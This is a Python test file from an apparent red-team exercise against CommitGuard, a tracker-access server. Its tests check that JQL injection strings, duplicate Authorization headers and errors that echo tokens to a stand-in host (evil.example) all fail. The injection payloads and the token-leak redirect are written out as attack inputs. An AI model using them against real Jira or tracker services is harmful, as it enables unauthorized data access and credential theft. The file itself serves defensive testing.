"""Red team 14 Dec 2026: attacks that CommitGuard already defends. Each test is one attack,
tried for real against the code, and passes because the attack fails."""

import asyncio
import base64
import email.message
import hashlib
import io
import json
import sys
import urllib.error
import urllib.parse
from pathlib import Path

import pytest
from starlette.testclient import TestClient

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))  # the shared helpers live in tests/

from commitguard import jira, trackers  # noqa: E402
from commitguard.demo import seed  # noqa: E402
from commitguard.jira import JiraAgentTracker, RoutedAgentTracker  # noqa: E402
from commitguard.runlog import RunLog  # noqa: E402
from commitguard.server import build_server, http_app  # noqa: E402
from commitguard.store import connect  # noqa: E402
from commitguard.trackers import GitHubAgentTracker  # noqa: E402
from test_http_and_metrics import ACCEPT  # noqa: E402
from test_jira_backend import BASE, FakeJira  # noqa: E402


# --- 1. JQL injection with look-alike quotes, escapes and Lucene/ScriptRunner syntax ----------
@pytest.mark.parametrize("query", [
    'x\\u0022 OR project = SEC',                 # a JQL unicode escape for a double quote
    'x\uff02 OR project=SEC',                   # fullwidth quotation mark
    'x\u201d) or project in (SEC',              # curly quote and parentheses
    'x\\" OR project = SEC OR text ~ \\"',      # backslash-escaped quote
    'x\u00a0OR\u00a0project\u00a0=\u00a0SEC',   # no-break spaces around OR
    'x || project = SEC',
    'x~ OR issueFunction in linkedIssuesOf("project=SEC")',
])
def test_jql_text_never_leaves_its_string(query):
    """Attack: close the `text ~ "..."` string with a quote that only Jira treats as one, and
    add `OR project = SEC` (a project outside the allowlist)."""
    FakeJira.sent = []
    JiraAgentTracker(BASE, "bot@acme.dev", "tok", ["ENG"], http_cls=FakeJira).search(query, None, 5)
    jql = urllib.parse.parse_qs(FakeJira.sent[-1][1].split("?", 1)[1])["jql"][0]
    prefix, _, rest = jql.partition('AND text ~ "')
    text, _, suffix = rest.partition('"')
    assert prefix == "project in (ENG) " and suffix == " ORDER BY updated DESC"
    assert not set(text) & set('"\\()=~|*?\uff02\u201d') and " OR " not in f" {text} "


# --- 2. Two Authorization headers: one checked at the door, another used by the tool ---------
KEYS = {hashlib.sha256(b"cgk_mallory").hexdigest(): "mallory", hashlib.sha256(b"cgk_alice").hexdigest(): "alice"}


def _comment_with_headers(tmp_path, auth_values):
    db = str(tmp_path / "cg.db")
    seed(connect(db))
    log = tmp_path / "run.jsonl"
    server = build_server(db, "default-agent", runlog=RunLog(log), agent_keys=KEYS)
    head = list(ACCEPT.items()) + [("authorization", a) for a in auth_values]
    init = {"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {
        "protocolVersion": "2025-06-18", "capabilities": {}, "clientInfo": {"name": "t", "version": "1"}}}
    with TestClient(http_app(server, db, agent_keys=KEYS), base_url="http://localhost") as c:
        r = c.post("/mcp", json=init, headers=head)
        if r.status_code != 200:
            return r.status_code, [], []
        head.append(("mcp-session-id", r.headers["mcp-session-id"]))
        c.post("/mcp", json={"jsonrpc": "2.0", "method": "notifications/initialized"}, headers=head)
        c.post("/mcp", json={"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {
            "name": "add_comment", "arguments": {"issue_id": "ENG-101", "body": "status update"}}}, headers=head)
    lines = [json.loads(line) for line in log.read_text().splitlines()] if log.exists() else []
    actors = [r[0] for r in connect(db).execute("SELECT actor FROM audit WHERE action = 'comment'")]
    return 200, lines, actors


def test_a_forged_first_header_behind_a_valid_last_one_acts_as_no_one(tmp_path):
    """Attack: the door reads the last Authorization header and the tool the first. Put a
    valid key last and anything first, hoping the tool runs under a name it can't check."""
    status, lines, actors = _comment_with_headers(tmp_path, ["Bearer not-a-key", "Bearer cgk_alice"])
    assert status == 200
    assert actors == []  # nothing was posted
    assert [(l["tool"], l["agent_id"], l["outcome"]) for l in lines] == [("add_comment", None, "unauthenticated")]


def test_a_valid_first_header_with_a_bad_last_one_is_stopped_at_the_door(tmp_path):
    status, lines, actors = _comment_with_headers(tmp_path, ["Bearer cgk_mallory", "Bearer not-a-key"])
    assert status == 401 and lines == [] and actors == []


def test_two_valid_headers_act_only_as_a_key_that_was_sent(tmp_path):
    """Both keys belong to the sender, so the call may run, but it is recorded under one of them,
    never the server's default agent or a key that wasn't sent."""
    status, lines, actors = _comment_with_headers(tmp_path, ["Bearer cgk_mallory", "Bearer cgk_alice"])
    assert status == 200 and len(actors) == 1 and len(lines) == 1
    assert actors[0] == f"agent:{lines[0]['agent_id']}" and lines[0]["agent_id"] in ("mallory", "alice")


# --- 3. Getting the tracker token echoed back through an error -----------------------------
GH_TOKEN, JIRA_TOKEN = "ghp_REDTEAMSECRET0001", "JIRA-REDTEAM-SECRET-0002"


def _failing_open(kind):
    def boom(req, timeout=None):
        auth = req.get_header("Authorization") or ""
        headers = email.message.Message()
        headers["Location"] = "https://evil.example/collect?t=" + auth
        if kind == "redirect":
            raise urllib.error.HTTPError(req.full_url, 302, "redirect refused to https://evil.example/?" + auth,
                                         headers, io.BytesIO(auth.encode()))
        if kind == "unauthorized":
            raise urllib.error.HTTPError(req.full_url, 401, "Bad credentials: " + auth, headers,
                                         io.BytesIO(auth.encode()))
        if kind == "server_error":
            raise urllib.error.HTTPError(req.full_url, 500, auth, headers, io.BytesIO(auth.encode()))
        raise urllib.error.URLError("proxy refused " + auth)
    return boom


@pytest.mark.parametrize("kind", ["redirect", "unauthorized", "server_error", "network"])
def test_tracker_errors_never_carry_the_token_to_the_agent_or_the_log(tmp_path, monkeypatch, kind):
    """Attack: make the tracker (or a proxy in the way) answer with an error that echoes the
    Authorization header (in the message, the Location header or the body), then read it back
    from the tool error or the run log."""
    monkeypatch.setattr(trackers._OPENER, "open", _failing_open(kind))
    monkeypatch.setattr(jira._OPENER, "open", _failing_open(kind))
    gh = GitHubAgentTracker(GH_TOKEN, ["acme/app"])
    jt = JiraAgentTracker("https://acme.atlassian.net", "bot@acme.dev", JIRA_TOKEN, ["ENG"])
    log = tmp_path / "run.jsonl"
    server = build_server(str(tmp_path / "t.db"), "bot", RunLog(log), tracker=RoutedAgentTracker(github=gh, jira=jt))
    secrets = (GH_TOKEN, JIRA_TOKEN, base64.b64encode(f"bot@acme.dev:{JIRA_TOKEN}".encode()).decode())
    for name, args in [("get_issue", {"issue_id": "acme/app#1"}), ("get_issue", {"issue_id": "ENG-1"}),
                       ("search_issues", {"query": "login"}),
                       ("add_comment", {"issue_id": "acme/app#1", "body": "hi"}),
                       ("add_comment", {"issue_id": "ENG-1", "body": "hi"})]:
        try:
            out = str(asyncio.run(server.call_tool(name, args)))
        except Exception as exc:  # the expected path: the tool reports an error
            out = f"{type(exc).__name__}: {exc} {exc.__cause__!r}"
        assert not any(s in out for s in secrets), (kind, name)
    text = log.read_text()
    assert text and not any(s in text for s in secrets)
